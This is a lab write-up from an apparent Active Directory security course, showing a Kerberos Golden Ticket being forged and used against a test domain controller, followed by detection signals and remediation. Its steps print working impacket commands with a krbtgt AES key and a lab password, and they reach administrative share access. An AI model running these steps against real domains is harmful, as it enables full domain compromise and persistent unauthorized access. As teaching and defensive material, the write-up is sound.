# Golden Ticket: Forge and Use

**Task 8**
**Technique:** T1558.001 Golden Ticket
**Attacker:** Kali `192.168.77.2` · **DC:** ws08-dc `192.168.77.53` · **Key used:** krbtgt AES256 (from Task 7)

## Overview

A Golden Ticket is a forged TGT signed with the `krbtgt` key. The KDC accepts it because the signature is valid, and a valid signature means the holder of the signing key is the authority. Once the signing key is held, the PAC inside the ticket can claim any identity, any group membership, and any lifetime. This KDC rejects RC4 for ticket use, so the ticket is forged with the `krbtgt` AES256 key recovered by DCSync in Task 7, not the NT hash.

**Clock note:** the DC's Kerberos clock was found to run about 8 hours ahead of the attack host by comparing the two clocks, so every Kerberos command here is wrapped in `faketime -f '+8h'` to stay inside the 5-minute tolerance.

## Steps

### 1. Recover the domain SID

The forge needs the domain SID, which any low-privilege user can read:

```
impacket-lookupsid 'ws08.local/student01:ChamplainWaze!@192.168.77.53' | grep -oE 'S-1-5-21-[0-9-]+' | head -1
```

<img width="970" height="85" alt="lookupsid returning the domain SID S-1-5-21-308431957-3598334045-657958698" src="https://github.com/user-attachments/assets/0aab0e53-8c0d-4b0c-9b3c-b71474b99e14" />

This returns `S-1-5-21-308431957-3598334045-657958698`.

### 2. Forge the AES256 Golden Ticket

`ticketer` mints a TGT claiming to be Administrator (RID 500) in Domain Admins (group 512), signed with the `krbtgt` AES256 key:

```
faketime -f '+8h' impacket-ticketer \
    -aesKey e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 \
    -domain ws08.local -user-id 500 -groups 512 Administrator
```

<img width="790" height="354" alt="ticketer forging and signing the Administrator Golden Ticket to Administrator.ccache" src="https://github.com/user-attachments/assets/2b9b2b55-c951-4fbf-b839-e64fc9c70664" />

This writes `/tmp/Administrator.ccache`. Each parameter is a claim written into the PAC: `-user-id 500` asserts the built-in Administrator, `-groups 512` asserts Domain Admins membership, and `-aesKey` is the `krbtgt` key that signs the whole thing and is the only reason the KDC will believe it.

### 3. Inspect the forged ticket

Passing the `krbtgt` AES key with `--aes` decrypts the PAC so the forged claims are visible:

```
impacket-describeTicket /tmp/Administrator.ccache \
    --aes e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
```

<img width="1078" height="1165" alt="describeTicket showing the decrypted PAC: Administrator, User RID 500, group 512 Domain Admins, 10-year lifetime" src="https://github.com/user-attachments/assets/80e9e4b7-079d-432d-8fda-f50ff8713436" />

The decrypted PAC confirms every forged claim:

| Claim | Value | What it asserts |
|---|---|---|
| User Name | Administrator | the identity being impersonated |
| User RID | 500 | the built-in Administrator account |
| Group RID / Groups | 512, decoded as Domain Admins | self-asserted Domain Admins membership |
| Service Name | krbtgt/WS08.LOCAL | it is a TGT |
| Start to End | 2026 to 2036 | a ~10-year lifetime, versus roughly 10 hours for a real TGT |
| KeyType | aes256_cts_hmac_sha1_96 (etype 18) | signed with the krbtgt AES256 key |
| Logon Domain SID | S-1-5-21-308431957-3598334045-657958698 | the target domain |

### 4. Use it with no credentials

Pointing a Kerberos-aware tool at the ticket cache authenticates with no password anywhere:

```
export KRB5CCNAME=/tmp/Administrator.ccache
printf 'use c$\nls\nexit\n' | KRB5_CONFIG=/tmp/krb5.conf faketime -f '+8h' \
    impacket-smbclient -k -no-pass ws08-dc.ws08.local -target-ip 192.168.77.53 -dc-ip 192.168.77.53
```

<img width="963" height="516" alt="smbclient listing the DC C$ share using only the forged ticket, no credentials" src="https://github.com/user-attachments/assets/8ea62ad9-57de-45d7-9213-b71474b99e14" />

`-k` authenticates purely with the forged ticket in `KRB5CCNAME`, and `-no-pass` confirms no credential was supplied. The DC's `C$` is listed in full, so the forged ticket grants administrative access to the domain controller with no password in the chain.

## Why the domain believes it

Authentication here is signature verification, not a password check. The KDC asks one question: is this TGT signed by the current `krbtgt` key? Because it is, the PAC inside is treated as truth regardless of what it claims. No password was ever proven; possession of the signing key was, and that is what the entire domain trusts.

Two consequences follow. First, password resets do not kill Golden Tickets: the PAC is signed by the `krbtgt` key, not by anything tied to Administrator's or svc_backup's current password, so resetting those accounts leaves the forged ticket fully valid. Second, only rotating the `krbtgt` key invalidates it, and because the previous key is kept valid for replication grace, it takes a double reset to fully evict a forged ticket (Task 14).

## What the KDC still sees

Using a Golden Ticket does generate TGS requests (event ID 4769), but for a user that never obtained a real TGT (no preceding 4768) and with an impossible ticket lifetime. That mismatch, a service-ticket request with no matching authentication and a 10-year validity, is the detection signal.

## Graded Deliverable

`krbtgt` compromise is treated as "assume total domain compromise" because the `krbtgt` key signs every TGT in the domain. Whoever holds it can mint a valid ticket for any identity, with any group membership and any lifetime, at will and offline, and nothing tied to user passwords revokes those tickets. Operationally the only cure is rotating the `krbtgt` account's password twice, with replication in between, so that both the current and the retained previous key are replaced and every forged ticket signed with the old key stops working.

## Remediation

- **Rotate `krbtgt` twice** after any suspected compromise, with time for replication between the two resets, to invalidate all forged tickets.
- **Alert on impossible lifetimes and PAC anomalies**, such as tickets valid for years or group claims that do not match the account.
- **Use Protected Users and tiered administration** so the blast radius of one stolen key is bounded and Domain Admin credentials are not exposed on workstations.
